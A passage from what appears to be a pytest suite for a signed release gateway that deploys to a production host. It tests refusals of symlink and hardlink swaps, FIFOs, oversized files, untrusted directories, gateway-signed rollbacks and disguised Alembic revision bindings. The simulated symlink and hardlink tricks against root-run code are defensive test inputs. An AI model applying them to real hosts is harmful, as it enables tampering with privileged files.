    reason = hw.hcfg.rejected / f"{name}.reason"
    assert not reason.is_symlink() and reason.read_text().startswith(("Refused", "FileNotFoundError"))


@pytest.mark.parametrize("which", ["outbox", "rejected", "run_root"])
def test_a_symlinked_inbox_rejected_or_run_directory_blocks_before_root_touches_it(hw, tmp_path, which):
    # The gateway can write its outbox; if it (or a writable parent) can swap a directory for a symlink, root would
    # glob, move or write inside the link's target (e.g. move /etc/docker/daemon.json into rejected/).
    signed_docs_release(hw)
    victim_dir = tmp_path / "etc-docker"
    victim_dir.mkdir()
    (victim_dir / "daemon.json").write_text('{"sequence": 1}')
    path = {"outbox": hw.cfg.outbox, "rejected": hw.hcfg.rejected, "run_root": hw.hcfg.run_root}[which]
    if path.exists():
        path.rename(tmp_path / f"{which}.real")
    path.symlink_to(victim_dir)
    out = step(hw)
    assert out["outcome"] == "BLOCKED" and "untrusted" in out["reason"] and hw.runs == []
    assert (victim_dir / "daemon.json").read_text() == '{"sequence": 1}' and len(list(victim_dir.iterdir())) == 1


def test_a_group_writable_parent_of_the_rejected_directory_blocks(hw):
    signed_docs_release(hw)
    parent = hw.hcfg.rejected.parent
    mode = parent.stat().st_mode & 0o7777
    parent.chmod(mode | 0o020)
    try:
        out = step(hw)
    finally:
        parent.chmod(mode)
    assert out["outcome"] == "BLOCKED" and ("untrusted" in out["reason"] or "root-only" in out["reason"]) \
        and hw.runs == []


def test_the_ledger_lock_is_root_only_so_a_reader_cannot_stall_the_host(hw):
    # The gateway group may read the ledger, but must not be able to open its lock: whoever can open it can hold
    # LOCK_EX and stall release_transaction, bootstrap and recovery forever.
    lock = hw.hcfg.ledger.with_name(hw.hcfg.ledger.name + ".lock")
    lock.write_text("")
    lock.chmod(0o644)                                     # e.g. left by an older version
    signed_docs_release(hw)
    assert step(hw)["outcome"] == "APPLIED"
    assert lock.stat().st_mode & 0o777 == 0o600


def test_a_symlinked_ledger_lock_is_refused(hw, tmp_path):
    victim = tmp_path / "victim"
    victim.write_text("x")
    victim.chmod(0o644)
    hw.hcfg.ledger.with_name(hw.hcfg.ledger.name + ".lock").symlink_to(victim)
    with pytest.raises(OSError):
        with rg._locked(hw.hcfg.ledger):
            pass
    assert victim.stat().st_mode & 0o777 == 0o644



# --------------------------------------------------------------------------- V3: inbox entries and directories

def test_a_directory_named_like_a_manifest_is_skipped_and_never_wedges_the_queue(hw):
    hw.cfg.outbox.mkdir(parents=True, exist_ok=True)
    junk = hw.cfg.outbox / "000001-x.json"
    junk.mkdir()
    os.mkfifo(hw.cfg.outbox / "000002-f.json")                         # nor a FIFO
    assert step(hw) == {"outcome": "IDLE"}
    assert junk.is_dir() and not hw.hcfg.rejected.exists()             # never moved into root's rejected/
    _, name = signed_docs_release(hw)
    assert step(hw)["outcome"] == "APPLIED"                            # the queue still moves


def test_a_hardlinked_manifest_is_rejected_unread(hw, tmp_path):
    _, name = signed_docs_release(hw)
    path = hw.cfg.outbox / f"{name}.json"
    os.link(path, tmp_path / "second-name")                            # e.g. a link to a root-only file
    out = step(hw)
    assert out["outcome"] == "REJECTED" and "link" in out["reason"] and hw.runs == []


def test_a_hardlinked_low_sequence_entry_does_not_jump_the_queue(hw, tmp_path):
    _, name = signed_docs_release(hw)
    other = tmp_path / "other.json"
    other.write_text(json.dumps({"sequence": 1}))
    os.link(other, hw.cfg.outbox / "000001-h.json")
    assert step(hw)["outcome"] == "APPLIED"                            # unreadable entries sort last


def test_a_symlinked_signature_is_rejected(hw, tmp_path):
    _, name = signed_docs_release(hw)
    sig = hw.cfg.outbox / f"{name}.sig"
    sig.rename(tmp_path / "real.sig")
    sig.symlink_to(tmp_path / "real.sig")
    assert step(hw)["outcome"] == "REJECTED" and hw.runs == []


def test_read_inbox_refuses_a_directory_and_a_fifo_without_hanging(tmp_path):
    import threading
    d = tmp_path / "d.json"
    d.mkdir()
    with pytest.raises(rg.Refused):
        host._read_inbox(d)
    fifo = tmp_path / "f.json"
    os.mkfifo(fifo)
    result = []

    def read():
        try:
            host._read_inbox(fifo)
        except rg.Refused as error:
            result.append(error)
    t = threading.Thread(target=read, daemon=True)
    t.start()
    t.join(5)
    assert result, "reading a FIFO must not block"


def test_read_inbox_checks_the_size_before_reading_and_after(tmp_path, monkeypatch):
    big = tmp_path / "big.json"
    big.write_bytes(b" " * (host.MAX_INBOX_FILE + 1))
    real_read = os.read
    monkeypatch.setattr(host.os, "read", lambda *a: pytest.fail("an oversized file must not be read"))
    with pytest.raises(rg.Refused, match="at most"):
        host._read_inbox(big)
    monkeypatch.setattr(host.os, "read", real_read)
    real_fstat = os.fstat

    def small(fd):                                                   # the file grew after fstat
        info = real_fstat(fd)
        return os.stat_result((info.st_mode, info.st_ino, info.st_dev, 1, info.st_uid, info.st_gid, 10,
                               info.st_atime, info.st_mtime, info.st_ctime))
    monkeypatch.setattr(host.os, "fstat", small)
    with pytest.raises(rg.Refused, match="at most"):
        host._read_inbox(big)


def test_untrusted_path_rules(tmp_path, monkeypatch):
    base = tmp_path / "base"
    base.mkdir(mode=0o755)
    leaf = base / "leaf"
    leaf.mkdir(mode=0o755)
    assert host.untrusted_path(leaf) is None
    assert host.untrusted_path(leaf / "missing" / "deeper") is None   # root creates the tail under a trusted parent
    leaf.chmod(0o775)
    assert "writable" in host.untrusted_path(leaf)                     # the leaf itself is checked (rejected, run_root)
    assert host.untrusted_path(leaf, writable_leaf=True) is None       # an inbox may be gateway-writable
    leaf.chmod(0o755)
    base.chmod(0o757)
    assert "writable" in host.untrusted_path(leaf, writable_leaf=True)  # world-writable parent
    base.chmod(0o755)
    monkeypatch.setattr(host.os, "geteuid", lambda: 4242)              # files owned by neither root nor this euid
    assert "owned by uid" in host.untrusted_path(leaf)


def test_untrusted_rejected_or_run_root_leaf_blocks(hw):
    signed_docs_release(hw)
    hw.hcfg.rejected.mkdir(mode=0o775)
    hw.hcfg.rejected.chmod(0o775)
    out = step(hw)
    assert out["outcome"] == "BLOCKED" and "untrusted" in out["reason"] and hw.runs == []


@pytest.mark.parametrize("which", ["identity_report", "ledger"])
def test_a_symlinked_report_or_ledger_directory_blocks_before_anything_is_written(hw, tmp_path, which):
    victim = tmp_path / "victim"
    victim.mkdir()
    link = tmp_path / "linkdir"
    link.symlink_to(victim)
    if which == "ledger":
        (victim / "ledger.json").write_text(hw.hcfg.ledger.read_text())
    setattr(hw.hcfg, which, link / ("identity.json" if which == "identity_report" else "ledger.json"))
    out = step(hw)
    assert out["outcome"] == "BLOCKED" and "untrusted" in out["reason"]
    assert not (victim / "identity.json").exists() and not (victim / "ledger.json.lock").exists()


def test_lock_blobs_are_size_checked_before_reading_and_only_for_a_recipe_change(hw, monkeypatch):
    """r112fix3 rehearsal: requirements.txt was read whole before its size was checked, also for releases that change
    no recipe. Git reports the size first and an oversized blob is never read; a non-recipe release reads no lock."""
    sha = hw.commit("docs", **{"docs/x.md": "x\n"})
    hw.push()
    sh(hw.hcfg.clone, "git", "fetch", "-q", "origin", "main")
    calls = []
    monkeypatch.setattr(host, "_lock_text", lambda cfg, s: calls.append(s))
    facts = host.host_facts(hw.hcfg, {"sha": sha, "parent_sha": hw.base}, json.loads(hw.hcfg.ledger.read_text()),
                            docker=hw.docker)
    assert facts["requirements"] is None and calls == []
    big = hw.commit("big lock", **{"requirements.txt": "a==1\n" + "#" * 100})
    hw.push()
    sh(hw.hcfg.clone, "git", "fetch", "-q", "origin", "main")
    monkeypatch.setattr(rg, "MAX_LOCK_BYTES", 50)
    reads = []
    real_run = rg.subprocess.run
    monkeypatch.setattr(rg.subprocess, "run", lambda argv, **kw: (reads.append(argv), real_run(argv, **kw))[1])
    with pytest.raises(rg.Refused, match="larger than 50 bytes"):
        rg.git_blob_text(hw.hcfg.clone, big, "requirements.txt", rg.MAX_LOCK_BYTES)
    assert [a[3:5] for a in reads] == [["cat-file", "-s"]]          # the blob itself was never read
    monkeypatch.setattr(rg.subprocess, "run", real_run)


def test_the_host_lock_reader_refuses_an_oversized_blob(hw, monkeypatch):
    big = hw.commit("big lock", **{"requirements.txt": "a==1\n" + "#" * 100})
    hw.push()
    sh(hw.hcfg.clone, "git", "fetch", "-q", "origin", "main")
    monkeypatch.setattr(rg, "MAX_LOCK_BYTES", 50)
    assert host._lock_text(hw.hcfg, big) is None
    monkeypatch.setattr(rg, "MAX_LOCK_BYTES", 2 << 20)
    assert host._lock_text(hw.hcfg, big).startswith("a==1")


def test_an_export_rule_is_rejected_before_the_ledger_goes_pending(hw):
    sha = hw.commit("import os", **{".gitattributes": "app/x.py export-subst\n", "app/x.py": "$Format:%s$\n"})
    hw.push()
    manifest = {"sha": sha, "parent_sha": hw.base}
    with pytest.raises(rg.Refused, match="differs from the hashed payload"):
        host.host_facts(hw.hcfg, manifest, json.loads(hw.hcfg.ledger.read_text()))
    assert "pending" not in json.loads(hw.hcfg.ledger.read_text())


def test_a_symlink_in_the_release_is_shipped_and_hashed_as_its_target(hw, tmp_path):
    (hw.work / "app").mkdir(exist_ok=True)
    (hw.work / "app" / "link.py").symlink_to("main.py")
    sha = hw.commit("symlink", **{"app/main.py": "x = 3\n"})
    hw.push()
    sh(hw.hcfg.clone, "git", "fetch", "-q", "origin", "main")
    out = tmp_path / "rel"
    out.mkdir()
    host.build_release(hw.hcfg, sha, out)                                 # the symlink's target text is hashed
    assert "app/link.py" in (out / "main.sha256").read_text()


def test_an_archive_with_an_unexpected_member_type_is_refused():
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as t:
        fifo = tarfile.TarInfo("app/pipe")
        fifo.type = tarfile.FIFOTYPE
        t.addfile(fifo)
    with pytest.raises(rg.Refused, match="unexpected entry"):
        rg.inputs_digest(buf.getvalue())



# --------------------------------------------------------------------------- F3: the driver accepts our RELEASE_DIR

def _driver_release_dir_regex() -> str:
    import re
    source = (Path(__file__).parents[1] / "scripts/deploy-company-os.sh").read_text()
    found = re.search(r'\[\[ ! "\$RELEASE_DIR" =~ (\S+) \]\]', source)
    assert found, "the driver's RELEASE_DIR check moved"
    return found.group(1)


def test_the_release_directory_matches_the_drivers_exact_check(hw):
    import re
    regex = _driver_release_dir_regex()
    assert regex.startswith("^/run/company-os-deploy/") and host.RUN_ROOT_PRODUCTION == Path("/run/company-os-deploy")
    local = regex.replace("/run/company-os-deploy", re.escape(str(host.RUN_ROOT)))
    signed_docs_release(hw)
    assert step(hw)["outcome"] == "APPLIED"
    run, = hw.runs
    assert re.fullmatch(local.strip("^$"), run["env"]["RELEASE_DIR"]), run["env"]["RELEASE_DIR"]
    names = [host._release_dir_name("a" * 40) for _ in range(500)]
    assert all(re.fullmatch(r"[0-9a-f]{40}\.[A-Za-z0-9]{8}", n) for n in names)
    assert not list(host.RUN_ROOT.iterdir())                            # cleaned up after the run


def test_run_root_is_pinned(hw, tmp_path):
    raw = {k: str(v) if isinstance(v, Path) else v for k, v in hw.hcfg.__dict__.items()}
    raw["inboxes"] = [str(p) for p in hw.hcfg.inboxes]
    raw["run_root"] = str(tmp_path / "elsewhere")
    with pytest.raises(rg.Refused, match="run_root"):
        host.Config(raw)


# --------------------------------------------------------------------------- F2: classify failures, never lose evidence

def _kept(hw, name):
    return (hw.cfg.outbox / f"{name}.json").exists() and (hw.cfg.outbox / f"{name}.sig").exists() \
        and not (hw.hcfg.rejected / f"{name}.json").exists()


@pytest.mark.parametrize("failure", [
    lambda hw, mp: mp.setattr(host, "build_release", lambda *a: (_ for _ in ()).throw(OSError("disk full"))),
    lambda hw, mp: mp.setattr(host, "build_release", lambda *a: (_ for _ in ()).throw(rg.Refused("archive"))),
    lambda hw, mp: mp.setattr(host, "build_release",
                              lambda *a: (_ for _ in ()).throw(__import__("subprocess").CalledProcessError(1, "git"))),
    lambda hw, mp: mp.setattr(host.shutil, "rmtree", (lambda real: lambda p, *a, **k: (_ for _ in ()).throw(
        PermissionError("cleanup")) if str(p).startswith(str(host.RUN_ROOT)) else real(p, *a, **k))(host.shutil.rmtree)),
    lambda hw, mp: mp.setattr(rg, "_append_history", lambda *a: (_ for _ in ()).throw(OSError("history"))),
])
def test_any_failure_after_pending_is_apply_failed_and_keeps_the_manifest(hw, monkeypatch, failure):
    _, name = signed_docs_release(hw)
    failure(hw, monkeypatch)
    out = step(hw)
    assert out["outcome"] == "APPLY_FAILED", out
    assert _kept(hw, name) and json.loads(hw.hcfg.ledger.read_text())["pending"]
    assert step(hw)["outcome"] == "WAITING_FOR_FOUNDER" and _kept(hw, name)


@pytest.mark.parametrize("failure", [
    lambda hw: setattr(hw.hcfg, "fetch_url", str(hw.tmp / "no-such-remote.git")),     # fetch fails
    lambda hw: setattr(hw.hcfg, "policy", hw.tmp / "no-such-policy.json"),             # policy unreadable
])
def test_an_infrastructure_failure_before_pending_is_retried_not_rejected(hw, failure):
    _, name = signed_docs_release(hw)
    good = (hw.hcfg.fetch_url, hw.hcfg.policy)
    failure(hw)
    out = step(hw)
    assert out["outcome"] == "RETRY_LATER", out
    assert _kept(hw, name) and "pending" not in json.loads(hw.hcfg.ledger.read_text())
    hw.hcfg.fetch_url, hw.hcfg.policy = good
    assert step(hw)["outcome"] == "APPLIED"


def test_a_commit_that_is_not_on_main_is_rejected_as_content(hw):
    _, name = signed_docs_release(hw)
    path = hw.cfg.outbox / f"{name}.json"
    m = json.loads(path.read_bytes())
    m["sha"] = "1" * 40                                                    # unknown commit: content, not infra
    raw = rg.canonical(m)
    path.write_bytes(raw)
    (hw.cfg.outbox / f"{name}.sig").write_text(rg.sign(raw, hw.keys["gateway"][0], rg.NS_RELEASE))
    out = step(hw)
    assert out["outcome"] == "REJECTED" and "main" in out["reason"]


def test_the_founder_reconciles_a_failed_release_on_the_host(hw, tmp_path):
    from tests.test_release_gateway import HOST
    _, name = signed_docs_release(hw)
    hw.driver_exit = 1
    assert step(hw)["outcome"] == "APPLY_FAILED"
    pending = json.loads(hw.hcfg.ledger.read_text())["pending"]
    st = {"kind": "reconcile", "host_id": HOST, "repository": "seerxo/os", "branch": "main", "nonce": "ab" * 16,
          "pending_digest": pending, "outcome": "failed", "release_sha": hw.base,
          "images": identity(hw.prod)[0], "configs": identity(hw.prod)[1],
          "issued_at": NOW.isoformat(), "expires_at": (NOW + timedelta(hours=1)).isoformat()}
    raw = rg.canonical(st)
    (tmp_path / "rec.json").write_bytes(raw)
    (tmp_path / "rec.sig").write_text(rg.sign(raw, hw.keys["founder"][0], rg.NS_RECONCILE))
    out = host.founder_statement(hw.hcfg, "reconcile", tmp_path / "rec.json", tmp_path / "rec.sig", now=NOW,
                                 observe=hw.prod.observe, machine_id=HOST)
    assert out == {"outcome": "RECONCILE_DONE", "last_sha": hw.base}
    assert (hw.cfg.outbox / f"{name}.failed").exists() and not (hw.cfg.outbox / f"{name}.json").exists()
    assert step(hw) == {"outcome": "IDLE"} and len(hw.runs) == 1                  # nothing re-applied



def test_a_busy_ledger_lock_is_retried_never_a_rejection(hw, monkeypatch):
    import fcntl
    _, name = signed_docs_release(hw)
    lock = hw.hcfg.ledger.with_name(hw.hcfg.ledger.name + ".lock")
    with rg._locked(hw.hcfg.ledger):
        pass
    holder = os.open(lock, os.O_RDONLY)
    fcntl.flock(holder, fcntl.LOCK_EX)
    monkeypatch.setattr(rg, "LOCK_TIMEOUT_S", 0.2)
    try:
        out = step(hw)
    finally:
        os.close(holder)
    assert out["outcome"] == "RETRY_LATER" and hw.runs == [] and _kept(hw, name)
    assert "pending" not in json.loads(hw.hcfg.ledger.read_text())
    assert step(hw)["outcome"] == "APPLIED"


# --------------------------------------------------------------------------- rollback: a new, reviewed, founder release

def _founder_inbox(hw, draft, signer="founder", name="x"):
    raw = rg.canonical(draft)
    inbox = hw.tmp / "founder-inbox"
    inbox.mkdir(exist_ok=True)
    (inbox / f"{draft['sequence']:06d}-{name}.json").write_bytes(raw)
    (inbox / f"{draft['sequence']:06d}-{name}.sig").write_text(rg.sign(raw, hw.keys[signer][0], rg.NS_RELEASE))


def _draft(hw):
    path = sorted(hw.cfg.founder_queue.iterdir())[-1]
    return json.loads(path.read_text())


def test_a_rollback_is_only_a_new_reviewed_founder_signed_release(hw):
    bad = hw.commit("bad change", **{"app/main.py": "x = 666\n"})
    hw.push()
    assert hw.tick()["outcome"] == "FOUNDER_REQUIRED"
    _founder_inbox(hw, _draft(hw), name="bad")
    assert step(hw)["outcome"] == "APPLIED" and hw.prod.running["api"]["git_sha"] == bad
    hw.report(bad)

    # Unknown / older target: pointing production back at the base commit directly is refused for every signer.
    older = {**_draft(hw), "sha": hw.base, "parent_sha": bad, "sequence": 8, "changed_paths": ["app/main.py"]}
    _founder_inbox(hw, older, name="older")
    out = step(hw)
    assert out["outcome"] == "REJECTED" and "does not descend" in out["reason"] and len(hw.runs) == 1

    # The rollback: a revert commit (its tree equals the base release's tree), through the full path.
    sh(hw.work, "git", "revert", "--no-edit", bad)
    revert = sh(hw.work, "git", "rev-parse", "HEAD")
    assert sh(hw.work, "git", "rev-parse", f"{revert}^{{tree}}") == sh(hw.work, "git", "rev-parse", f"{hw.base}^{{tree}}")
    hw.push()
    assert hw.tick()["outcome"] == "FOUNDER_REQUIRED"                   # the gateway never signs it (HIGH)
    draft = _draft(hw)
    assert draft["sha"] == revert and draft["approver"] == "founder"

    _founder_inbox(hw, {**draft, "approver": "gateway"}, signer="gateway", name="gw")   # gateway-signed rollback
    out = step(hw)
    assert out["outcome"] == "REJECTED" and len(hw.runs) == 1, out       # the gateway never ships a revert
    assert "founder" in out["reason"]

    rejected = dict(draft)                                              # founder-signed, reviewer REJECT
    packet = rg.review_packet("seerxo/os", bad, revert, rg.git_release_diff(hw.work, bad, revert), "cd" * 16)
    att = rg.attestation("codex", packet, {"verdict": "REJECT", "fingerprint": packet["fingerprint"],
                                           "findings": ["no"]}, NOW.isoformat())
    rejected["evidence"] = {**draft["evidence"], "review": {"nonce": "cd" * 16, "attestation": att, "signature": rg.sign(
        rg.canonical(att), hw.keys["reviewer"][0], rg.NS_REVIEW)}}
    _founder_inbox(hw, rejected, name="rej")
    out = step(hw)
    assert out["outcome"] == "REJECTED" and "does not approve" in out["reason"]

    _founder_inbox(hw, draft, name="ok")                                # founder + reviewer APPROVE + checks
    out = step(hw)
    assert out["outcome"] == "APPLIED" and out["sha"] == revert and out["approver"] == "founder"


def _founder_release(hw, message, files, name):
    sha = hw.commit(message, **files)
    hw.push()
    assert hw.tick()["outcome"] == "FOUNDER_REQUIRED"
    _founder_inbox(hw, _draft(hw), name=name)
    assert step(hw)["outcome"] == "APPLIED" and hw.prod.running["api"]["git_sha"] == sha
    hw.report(sha)
    return sha


def test_a_declared_rollback_is_refused_and_the_same_revert_ships_as_a_forward_release(hw):
    good = _founder_release(hw, "good", {"app/main.py": "x = 2\n"}, "good")
    bad = _founder_release(hw, "bad", {"app/main.py": "x = 666\n"}, "bad")
    sh(hw.work, "git", "revert", "--no-edit", bad)
    revert = sh(hw.work, "git", "rev-parse", "HEAD")
    hw.push()
    assert hw.tick()["outcome"] == "FOUNDER_REQUIRED"
    draft = _draft(hw)
    assert draft["sha"] == revert and draft["payload_digest"] == rg.payload_digest(rg.payload_listing(hw.work, good))

    # Founder-signed, reviewed, exact payload of an applied release: a declared rollback is still refused.
    _founder_inbox(hw, {**draft, "rollback_to": good}, name="declared")
    out = step(hw)
    assert out["outcome"] == "REJECTED" and "declared rollback is disabled" in out["reason"] and len(hw.runs) == 2

    # The recovery path: the same revert without rollback_to is the next founder-signed release.
    _founder_inbox(hw, draft, name="forward")
    out = step(hw)
    assert out == {"outcome": "APPLIED", "sha": revert, "sequence": draft["sequence"], "approver": "founder"}, out
    assert hw.prod.running["api"]["image"] == bound_for_inputs(hw.inputs_of(good))["api"]


def test_a_revert_can_also_arrive_as_an_ordinary_forward_release(hw):
    """The same revert with no rollback_to is an ordinary founder-signed release, applied the same way."""
    good = _founder_release(hw, "good", {"app/main.py": "x = 2\n"}, "good")
    bad = _founder_release(hw, "bad", {"app/main.py": "x = 666\n"}, "bad")
    sh(hw.work, "git", "revert", "--no-edit", bad)
    revert = sh(hw.work, "git", "rev-parse", "HEAD")
    hw.push()
    assert hw.tick()["outcome"] == "FOUNDER_REQUIRED"
    draft = _draft(hw)
    assert draft["sha"] == revert and draft["images"] == bound_for_inputs(hw.inputs_of(revert))
    _founder_inbox(hw, draft, name="forward")
    out = step(hw)
    assert out["outcome"] == "APPLIED" and out["sha"] == revert and out["approver"] == "founder", out
    assert hw.prod.running["api"]["image"] == bound_for_inputs(hw.inputs_of(good))["api"]


SET_LIKE_KEYS = ["Binds", "CapAdd", "CapDrop", "DeviceCgroupRules", "DeviceRequests", "Devices", "Dns",
                 "DnsOptions", "DnsSearch", "ExtraHosts", "GroupAdd", "Links", "MaskedPaths", "ReadonlyPaths",
                 "SecurityOpt", "Ulimits", "VolumesFrom"]


def test_the_set_like_list_is_the_tested_one():
    assert host.SET_LIKE - {"Env"} == set(SET_LIKE_KEYS)       # a key dropped from SET_LIKE fails here


@pytest.mark.parametrize("key", SET_LIKE_KEYS)
def test_every_set_like_list_is_order_independent(key):
    import copy
    a, b = copy.deepcopy(BASE_INFO), copy.deepcopy(BASE_INFO)
    a["HostConfig"][key] = ["one", "two", {"k": "v"}]
    b["HostConfig"][key] = [{"k": "v"}, "two", "one"]
    assert _digest(a) == _digest(b), key                               # a reordering never blocks a release
    b["HostConfig"][key] = ["one", "two"]
    assert _digest(a) != _digest(b), key                               # but a removed entry is a change


def test_founder_commands_refuse_an_untrusted_ledger_directory(hw, tmp_path):
    from tests.test_release_gateway import HOST
    victim = tmp_path / "victim"
    victim.mkdir()
    link = tmp_path / "linkdir"
    link.symlink_to(victim)
    hw.hcfg.ledger = link / "ledger.json"
    (tmp_path / "st.json").write_bytes(b"{}")
    (tmp_path / "st.sig").write_text("")
    for kind in ("bootstrap", "recover", "reconcile"):
        with pytest.raises(rg.Refused, match="untrusted"):
            host.founder_statement(hw.hcfg, kind, tmp_path / "st.json", tmp_path / "st.sig", now=NOW,
                                   observe=hw.prod.observe, machine_id=HOST)
    assert list(victim.iterdir()) == []                                 # nothing written through the link


# --------------------------------------------------------------------------- B-7 compose, B-8 migration_to

def founder_signs(hw, draft_changes):
    draft = json.loads(next(hw.cfg.founder_queue.iterdir()).read_text()) | draft_changes
    raw = rg.canonical(draft)
    inbox = hw.tmp / "founder-inbox"
    inbox.mkdir(exist_ok=True)
    (inbox / "000007.json").write_bytes(raw)
    (inbox / "000007.sig").write_text(rg.sign(raw, hw.keys["founder"][0], rg.NS_RELEASE))
    return inbox


def migration(rev, down):
    return {"migrations/versions/m.py": f'revision = "{rev}"\ndown_revision = {down!r}\n'}


@pytest.mark.parametrize("migration_to", ["", "fedcba987654"])
def test_b8_a_schema_change_applies_only_with_the_founder_signed_head(hw, migration_to):
    hw.commit("schema", **{"app/main.py": "x = 3\n"}, **migration("abcdef012345", None))
    hw.push()
    assert hw.tick()["outcome"] == "FOUNDER_REQUIRED"
    inbox = founder_signs(hw, {"migration_to": migration_to})
    out = step(hw)
    assert out["outcome"] == "REJECTED" and "single Alembic head" in out["reason"], out
    assert hw.runs == [] and "pending" not in json.loads(hw.hcfg.ledger.read_text())   # refused BEFORE pending
    assert not (inbox / "000007.json").exists()


def test_b8_a_migration_to_without_a_schema_change_is_refused(hw):
    hw.commit("app", **{"app/main.py": "x = 4\n"})
    hw.push()
    hw.tick()
    founder_signs(hw, {"migration_to": "abcdef012345"})
    out = step(hw)
    assert out["outcome"] == "REJECTED" and hw.runs == [], out


def test_infrastructure_and_migrations_are_high_even_if_the_policy_calls_everything_low():
    policy = {"max_changed_paths": 50, "high_risk_paths": ["Dockerfile"], "low_risk_paths": ["*", "*/*", "*/*/*"]}
    for path in ("migrations/versions/m.py", "docker-compose.yml", "Dockerfile", "scripts/deploy-company-os.sh",
                 "scripts/company-os.cron", "ops/company-coder-pause.compose.yml"):
        assert rg.classify([path], policy) == "high", path
    assert rg.classify(["docs/x.md"], policy) == "low"


def test_b7_a_founder_signed_compose_change_applies_with_the_host_files_own_hash(hw):
    sha = hw.commit("compose", **{"docker-compose.yml": "services: {x: {}}\n"})
    hw.push()
    assert hw.tick()["outcome"] == "FOUNDER_REQUIRED"
    founder_signs(hw, {})
    out = step(hw)
    assert out["outcome"] == "APPLIED" and out["sha"] == sha, out
    run, = hw.runs
    assert run["env"]["ACK_COMPOSE"] == hashlib.sha256(b"\n").hexdigest()[:12]    # the host file it replaces
    assert run["env"]["ACK_OVERRIDES"] == "" and run["env"]["AUTOMATIC"] == "true"


def test_b7_an_unchanged_compose_sends_no_acknowledgement(hw):
    signed_docs_release(hw)
    assert step(hw)["outcome"] == "APPLIED"
    assert hw.runs[0]["env"]["ACK_COMPOSE"] == ""


def test_b7_a_compose_change_claimed_by_the_gateway_is_refused_before_pending(hw):
    hw.commit("compose", **{"docker-compose.yml": "services: {x: {}}\n"})
    hw.push()
    hw.tick()
    raw = rg.canonical(json.loads(next(hw.cfg.founder_queue.iterdir()).read_text()) | {"approver": "gateway"})
    inbox = hw.tmp / "founder-inbox"
    inbox.mkdir()
    (inbox / "000007.json").write_bytes(raw)
    (inbox / "000007.sig").write_text(rg.sign(raw, hw.keys["gateway"][0], rg.NS_RELEASE))
    out = step(hw)
    assert out["outcome"] == "REJECTED" and hw.runs == [], out
    assert "pending" not in json.loads(hw.hcfg.ledger.read_text())


@pytest.mark.parametrize("host_compose", ["services: {manual: {}}\n", None])
def test_b7_a_host_compose_that_is_not_the_applied_releases_blocks_everything(hw, host_compose):
    sha, name = signed_docs_release(hw)
    if host_compose is None:
        host.HOST_COMPOSE.unlink()
    else:
        host.HOST_COMPOSE.write_text(host_compose)
    out = step(hw)
    assert out["outcome"] == "BLOCKED" and "docker-compose.yml" in out["reason"], out
    assert hw.runs == [] and (hw.cfg.outbox / f"{name}.json").exists()           # kept for after the reconcile
    assert "pending" not in json.loads(hw.hcfg.ledger.read_text())


# --------------------------------------------------------------------------- #395 review: parser, paths, entries

def migration_repo(tmp_path, files):
    repo = tmp_path / "m"
    for path, text in files.items():
        f = repo / "migrations/versions" / path
        f.parent.mkdir(parents=True, exist_ok=True)
        f.write_text(text)
    sh(repo, "git", "init", "-q")
    sh(repo, "git", "add", "-A")
    sh(repo, "git", "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "m")
    return repo, sh(repo, "git", "rev-parse", "HEAD")


def test_a_docstring_that_mentions_a_revision_never_becomes_a_head(tmp_path):
    repo, sha = migration_repo(tmp_path, {
        "a.py": 'revision = "aaaaaaaaaaaa"\ndown_revision = None\n',
        "b.py": '"""Example:\nrevision = "ffffffffffff"\n"""\nrevision = "bbbbbbbbbbbb"\ndown_revision = "aaaaaaaaaaaa"\n'})
    assert rg.alembic_heads(repo, sha) == {"bbbbbbbbbbbb"}


def test_a_merge_revision_tuple_over_several_lines_closes_both_parents(tmp_path):
    repo, sha = migration_repo(tmp_path, {
        "a.py": 'revision = "aaaaaaaaaaaa"\ndown_revision = None\n',
        "b.py": 'revision = "bbbbbbbbbbbb"\ndown_revision = "aaaaaaaaaaaa"\n',
        "c.py": 'revision = "cccccccccccc"\ndown_revision = "aaaaaaaaaaaa"\n',
        "d.py": 'revision: str = "dddddddddddd"\ndown_revision: tuple = (\n    "bbbbbbbbbbbb",\n    "cccccccccccc",\n)\n'})
    assert rg.alembic_heads(repo, sha) == {"dddddddddddd"}


@pytest.mark.parametrize("text", [
    'down_revision = None\n',                                         # no revision at all
    'revision = "aaaaaaaaaaaa"\nrevision = "bbbbbbbbbbbb"\ndown_revision = None\n',   # assigned twice
    'revision = make()\ndown_revision = None\n',                      # not a literal
    'revision = "AAAA"\ndown_revision = None\n',                      # not 12 lowercase hex
    'revision = "aaaaaaaaaaaa"\ndown_revision = 7\n',                 # malformed parent
    'revision = (\n',                                                 # does not parse
])
def test_a_migration_file_the_host_cannot_read_exactly_refuses(tmp_path, text):
    repo, sha = migration_repo(tmp_path, {"a.py": text})
    with pytest.raises(rg.Refused):
        rg.alembic_heads(repo, sha)


def test_the_gateway_trust_path_and_runtime_inputs_are_always_high():
    policy = {"max_changed_paths": 50, "high_risk_paths": ["x"], "low_risk_paths": ["*", "*/*", "*/*/*"]}
    for path in ("alembic.ini", "requirements.txt", "app/release_gateway.py", "app/review_signer.py",
                 "app/release_host.py", "app/release_gateway_service.py"):
        assert rg.classify([path], policy) == "high", path


def test_a_symlink_in_a_low_risk_path_is_never_released_by_the_gateway(hw):
    (hw.work / "docs").mkdir(exist_ok=True)
    os.symlink("../app/main.py", hw.work / "docs/LINK.md")
    sha = hw.commit("link")
    hw.push()
    assert rg.git_nonregular_paths(hw.work, hw.base, sha) == ["docs/LINK.md"]
    assert hw.tick()["outcome"] == "FOUNDER_REQUIRED"                     # never SIGNED by the gateway


# --------------------------------------------------------------------------- #399 notes

OK_HEAD = 'revision = "aaaaaaaaaaaa"\ndown_revision = None\n'


@pytest.mark.parametrize("extra", [
    'if True:\n    revision = "bbbbbbbbbbbb"\n',                          # nested block
    'revision2, x = 1, 2\nrevision, x = "bbbbbbbbbbbb", 1\n',             # tuple unpacking
    'def f():\n    global revision\n    revision = "bbbbbbbbbbbb"\nf()\n',   # function with global
    'for down_revision in ["bbbbbbbbbbbb"]:\n    pass\n',                # loop target
    'from x import revision\n',                                         # import binding
    'match "bbbbbbbbbbbb":\n    case revision:\n        pass\n',           # pattern capture (Codex, 690486d)
    'match [1]:\n    case [*revision]:\n        pass\n',                    # starred pattern capture (Codex)
    'match {"x": 1}:\n    case {**revision}:\n        pass\n',              # mapping rest capture (Codex)
    'try:\n    raise ValueError()\nexcept ValueError as revision:\n    pass\n',  # exception capture (Codex)
    'match "b":\n    case revision:\n        pass\n',                    # MatchAs capture
